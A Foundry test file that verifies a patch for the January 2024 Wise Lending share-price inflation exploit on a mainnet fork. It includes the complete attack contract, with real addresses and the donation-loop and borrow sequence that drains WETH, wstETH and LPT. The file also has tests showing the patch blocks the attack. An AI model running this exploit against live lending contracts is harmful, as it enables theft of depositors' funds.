// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Wise Lending (Jan 2024) lending-share price inflation.
//
// The fix (patch/fix.diff): after every pool action, `_compareSharePrice()` also
// reverts when the lending share price exceeds `_getCurrentSharePriceMax()`
// (1.0 + 10x per year since the pool's inception) - the cap Wise Lending shipped in
// its post-exploit code. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-01-WiseLending03_exp --match-path test/WiseLending03_patch.sol -vv

interface IWiseLendingP {
    function depositExactAmount(uint256 _nftId, address _poolToken, uint256 _amount) external returns (uint256);
    function withdrawExactShares(uint256 _nftId, address _poolToken, uint256 _shares) external returns (uint256);
    function withdrawExactAmount(uint256 _nftId, address _poolToken, uint256 _withdrawAmount) external returns (uint256);
    function getPositionLendingShares(uint256 _nftId, address _poolToken) external view returns (uint256);
    function getTotalPool(address _poolToken) external view returns (uint256);
    function lendingPoolData(address _poolToken)
        external
        view
        returns (uint256 pseudoTotalPool, uint256 totalDepositShares, uint256 collateralFactor);
    function borrowExactAmount(uint256 _nftId, address _poolToken, uint256 _amount) external returns (uint256);
}

interface IPoolP is IERC20 {
    function depositExactAmount(uint256 _underlyingLpAssetAmount) external returns (uint256, uint256);
    function withdrawExactShares(uint256 _shares) external returns (uint256);
}

interface IPositionsP is IERC721 {
    function mintPosition() external returns (uint256);
}

IERC20 constant PENDLE_LPT = IERC20(0xC374f7eC85F8C7DE3207a10bB1978bA104bdA3B2);
IPoolP constant LPT_POOL_TOKEN = IPoolP(0xB40b073d7E47986D3A45Ca7Fd30772C25A2AD57f);
IWiseLendingP constant WISE_LENDING = IWiseLendingP(0x37e49bf3749513A02FA535F0CbC383796E8107E4);
IERC20 constant WSTETH = IERC20(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
IERC20 constant WETH_T = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IPositionsP constant POSITION_NFTS = IPositionsP(0x32E0A7F7C4b1A19594d25bD9b63EBA912b1a5f61);

/// The attack from test/WiseLending03_exp.sol (testExploit), moved into its own contract
/// so it can run against both versions. Same calls, same amounts.
contract WiseAttacker {
    PatchHelper[6] helpers;

    function run() external {
        PENDLE_LPT.approve(address(LPT_POOL_TOKEN), type(uint256).max);
        LPT_POOL_TOKEN.depositExactAmount(PENDLE_LPT.balanceOf(address(this)));
        LPT_POOL_TOKEN.approve(address(WISE_LENDING), type(uint256).max);

        // reduce the pool to pseudoTotalPool = 2, totalDepositShares = 1
        WISE_LENDING.withdrawExactShares(
            8, address(LPT_POOL_TOKEN), WISE_LENDING.getPositionLendingShares(8, address(LPT_POOL_TOKEN))
        );
        (uint256 underlyingAmount, uint256 shareAmount,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));

        // donation loop: deposit 2u - 1 (mints 1 share), withdraw 1 (burns 1 share)
        while (underlyingAmount / shareAmount < 36 ether) {
            WISE_LENDING.depositExactAmount(8, address(LPT_POOL_TOKEN), underlyingAmount * 2 - 1);
            WISE_LENDING.withdrawExactAmount(8, address(LPT_POOL_TOKEN), 1);
            (underlyingAmount, shareAmount,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
        }

        WISE_LENDING.depositExactAmount(8, address(LPT_POOL_TOKEN), 6 * underlyingAmount);

        for (uint256 i = 0; i < 6; i++) {
            helpers[i] = new PatchHelper();
        }
        _borrow(0, WSTETH, 43_767_595_652_604_943_692);
        _borrow(1, WSTETH, 50_020_109_317_262_792_792);
        _borrow(2, LPT_POOL_TOKEN, 23_443_463_776_915_873_010);
        _borrow(3, WETH_T, 73_498_936_139_651_450_633);
        _borrow(4, LPT_POOL_TOKEN, 27_742_814_258_725_671_652);
        _borrow(5, LPT_POOL_TOKEN, 48_332_561_371_175_655_788);

        WISE_LENDING.withdrawExactAmount(8, address(LPT_POOL_TOKEN), WISE_LENDING.getTotalPool(address(LPT_POOL_TOKEN)));
        LPT_POOL_TOKEN.withdrawExactShares(LPT_POOL_TOKEN.balanceOf(address(this)));
    }

    function _borrow(uint256 i, IERC20 asset, uint256 debt) internal {
        (uint256 underlyingAmount, uint256 shareAmount,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
        LPT_POOL_TOKEN.transfer(address(helpers[i]), underlyingAmount / shareAmount + 10);
        helpers[i].borrow(asset, underlyingAmount / shareAmount + 1, debt);
    }
}

/// Helper from test/WiseLending03_exp.sol, verbatim apart from the name.
contract PatchHelper {
    function borrow(IERC20 asset, uint256 collateralAmount, uint256 debtAmount) external {
        uint256 positionId = POSITION_NFTS.mintPosition();
        LPT_POOL_TOKEN.approve(address(WISE_LENDING), type(uint256).max);
        WISE_LENDING.depositExactAmount(positionId, address(LPT_POOL_TOKEN), collateralAmount);
        WISE_LENDING.borrowExactAmount(positionId, address(asset), debtAmount);
        WISE_LENDING.withdrawExactAmount(positionId, address(LPT_POOL_TOKEN), 1);
        asset.transfer(msg.sender, asset.balanceOf(address(this)));
        LPT_POOL_TOKEN.transfer(msg.sender, LPT_POOL_TOKEN.balanceOf(address(this)));
    }

    function onERC721Received(address, address, uint256, bytes memory) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract WiseLending03PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x37e49bf3749513a02fa535f0cbc383796e8107e4.hex";
    address constant HISTORICAL_ATTACKER = 0x91c49Cc7FBfE8f70AceEb075952cD64817f9d82c;
    uint256 constant SEED = 520_539_781_914_590_517_894; // PendleLPT, as in the PoC
    // RESTRICTION_FACTOR of the patch: 10 * 1e36 / (1e18 * 52 weeks)
    uint256 constant E36 = 1e36;
    uint256 constant PRECISION_FACTOR_YEAR = 1e18 * 52 weeks;
    uint256 constant RESTRICTION_FACTOR = 10 * E36 / PRECISION_FACTOR_YEAR;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_992_907);
        vm.label(address(PENDLE_LPT), "PendleLPT");
        vm.label(address(LPT_POOL_TOKEN), "LPTPoolToken");
        vm.label(address(WISE_LENDING), "WiseLending");
        vm.label(address(WSTETH), "wstETH");
        vm.label(address(WETH_T), "WETH");
        vm.label(address(POSITION_NFTS), "PositionNFTs");
    }

    function _applyPatch() internal {
        vm.etch(address(WISE_LENDING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at this test's first CREATE address.
    function _deployAttacker() internal returns (WiseAttacker) {
        return new WiseAttacker{salt: bytes32(uint256(0x5afe))}();
    }

    /// Same setup as the PoC: seed PendleLPT and hand position #8 to `to`.
    function _seed(address to) internal {
        deal(address(PENDLE_LPT), to, SEED);
        vm.prank(HISTORICAL_ATTACKER);
        POSITION_NFTS.transferFrom(HISTORICAL_ATTACKER, to, 8);
    }

    struct Snap {
        uint256 wiseWeth;
        uint256 wiseWsteth;
        uint256 wiseLpt;
        uint256 pseudoTotalPool;
        uint256 totalDepositShares;
    }

    function _snap() internal view returns (Snap memory s) {
        s.wiseWeth = WETH_T.balanceOf(address(WISE_LENDING));
        s.wiseWsteth = WSTETH.balanceOf(address(WISE_LENDING));
        s.wiseLpt = LPT_POOL_TOKEN.balanceOf(address(WISE_LENDING));
        (s.pseudoTotalPool, s.totalDepositShares,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
    }

    /// Control: on the original code the attack drains WETH, wstETH and the LPT pool.
    function test_vulnerable_exploitDrainsPools() public {
        WiseAttacker attacker = _deployAttacker();
        _seed(address(attacker));
        Snap memory b = _snap();
        attacker.run();
        Snap memory a = _snap();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH_T.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker wstETH", WSTETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker PendleLPT", PENDLE_LPT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: WiseLending WETH lost", b.wiseWeth - a.wiseWeth, 18);
        emit log_named_decimal_uint("vulnerable: WiseLending wstETH lost", b.wiseWsteth - a.wiseWsteth, 18);
        assertEq(WETH_T.balanceOf(address(attacker)), 73_498_936_139_651_450_633, "WETH stolen");
        assertEq(WSTETH.balanceOf(address(attacker)), 93_787_704_969_867_736_484, "wstETH stolen");
    }

    /// The same attack against the patched code reverts; no asset leaves WiseLending.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        WiseAttacker attacker = _deployAttacker();
        _seed(address(attacker));
        Snap memory b = _snap();

        vm.expectRevert(abi.encodeWithSignature("SharePriceIncreasedTooMuch()"));
        attacker.run();

        Snap memory a = _snap();
        assertEq(a.wiseWeth, b.wiseWeth, "WETH stays in WiseLending");
        assertEq(a.wiseWsteth, b.wiseWsteth, "wstETH stays in WiseLending");
        assertEq(a.wiseLpt, b.wiseLpt, "LPT stays in WiseLending");
        assertEq(a.pseudoTotalPool, b.pseudoTotalPool, "LPT pool unchanged");
        assertEq(a.totalDepositShares, b.totalDepositShares, "LPT shares unchanged");
        assertEq(WETH_T.balanceOf(address(attacker)), 0, "no WETH for the attacker");
        assertEq(WSTETH.balanceOf(address(attacker)), 0, "no wstETH for the attacker");
        assertEq(PENDLE_LPT.balanceOf(address(attacker)), SEED, "attacker keeps only its seed");
        emit log_named_decimal_uint("patched: WiseLending WETH kept", a.wiseWeth, 18);
        emit log_named_decimal_uint("patched: WiseLending wstETH kept", a.wiseWsteth, 18);
    }

    /// Where the patched code stops the donation loop: the first action that would push the
    /// lending share price above the cap reverts.
    function test_patched_donationLoopStopsAtCap() public {
        _applyPatch();
        _seed(address(this));
        PENDLE_LPT.approve(address(LPT_POOL_TOKEN), type(uint256).max);
        LPT_POOL_TOKEN.depositExactAmount(PENDLE_LPT.balanceOf(address(this)));
        LPT_POOL_TOKEN.approve(address(WISE_LENDING), type(uint256).max);
        WISE_LENDING.withdrawExactShares(
            8, address(LPT_POOL_TOKEN), WISE_LENDING.getPositionLendingShares(8, address(LPT_POOL_TOKEN))
        );
        (uint256 u, uint256 s,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
        assertEq(u, 2);
        assertEq(s, 1);

        uint256 cap = block.timestamp * RESTRICTION_FACTOR + 1e18; // pre-fix pool: initialTimeStamp = 0
        emit log_named_decimal_uint("share price cap (underlying per share)", cap, 18);

        uint256 loops;
        bool blocked;
        string memory blockedAt;
        while (u / s < 36 ether) {
            try WISE_LENDING.depositExactAmount(8, address(LPT_POOL_TOKEN), u * 2 - 1) {}
            catch (bytes memory err) {
                assertEq(bytes4(err), bytes4(keccak256("SharePriceIncreasedTooMuch()")));
                (blocked, blockedAt) = (true, "deposit");
                break;
            }
            (uint256 du, uint256 ds,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
            emit log_named_uint("  after deposit: pseudoTotalPool (2 shares)", du);
            assertLe(du * 1e18 / ds, cap, "price stays under the cap");
            try WISE_LENDING.withdrawExactAmount(8, address(LPT_POOL_TOKEN), 1) {}
            catch (bytes memory err) {
                assertEq(bytes4(err), bytes4(keccak256("SharePriceIncreasedTooMuch()")));
                (blocked, blockedAt) = (true, "withdraw of 1 wei");
                break;
            }
            (u, s,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
            assertLe(u * 1e18 / s, cap, "price stays under the cap");
            loops++;
        }
        emit log_named_uint("completed donation loops", loops);
        emit log_named_string("reverted on", blockedAt);
        emit log_named_uint("highest pseudoTotalPool with 1 share", u);
        assertTrue(blocked, "loop must be stopped by the cap");
        assertLt(u, 1000, "share price stays below 1000 wei per share-wei");
    }

    /// Honest users can still lend, withdraw and borrow on the patched contract.
    function test_patched_depositWithdrawBorrowStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(PENDLE_LPT), alice, 10 ether);

        vm.startPrank(alice);
        PENDLE_LPT.approve(address(LPT_POOL_TOKEN), type(uint256).max);
        LPT_POOL_TOKEN.depositExactAmount(10 ether);
        uint256 lpt = LPT_POOL_TOKEN.balanceOf(alice);
        LPT_POOL_TOKEN.approve(address(WISE_LENDING), type(uint256).max);
        uint256 id = POSITION_NFTS.mintPosition();

        (uint256 u0, uint256 s0,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
        uint256 shares = WISE_LENDING.depositExactAmount(id, address(LPT_POOL_TOKEN), lpt);
        assertGt(shares, 0, "deposit mints shares");
        assertEq(WISE_LENDING.getPositionLendingShares(id, address(LPT_POOL_TOKEN)), shares);

        uint256 borrowed = 0.5 ether;
        WISE_LENDING.borrowExactAmount(id, address(WETH_T), borrowed);
        assertEq(WETH_T.balanceOf(alice), borrowed, "borrow pays out WETH");

        // partial withdraw of collateral still allowed while the loan is healthy
        WISE_LENDING.withdrawExactAmount(id, address(LPT_POOL_TOKEN), lpt / 10);
        assertEq(LPT_POOL_TOKEN.balanceOf(alice), lpt / 10, "withdraw pays out LPT");
        vm.stopPrank();

        (uint256 u1, uint256 s1,) = WISE_LENDING.lendingPoolData(address(LPT_POOL_TOKEN));
        assertGe(u1 * 1e18 / s1, u0 * 1e18 / s0, "share price did not drop");
        emit log_named_decimal_uint("alice LPT deposited", lpt, 18);
        emit log_named_decimal_uint("alice WETH borrowed", borrowed, 18);
        emit log_named_decimal_uint("LPT pool share price", u1 * 1e18 / s1, 18);
    }
}
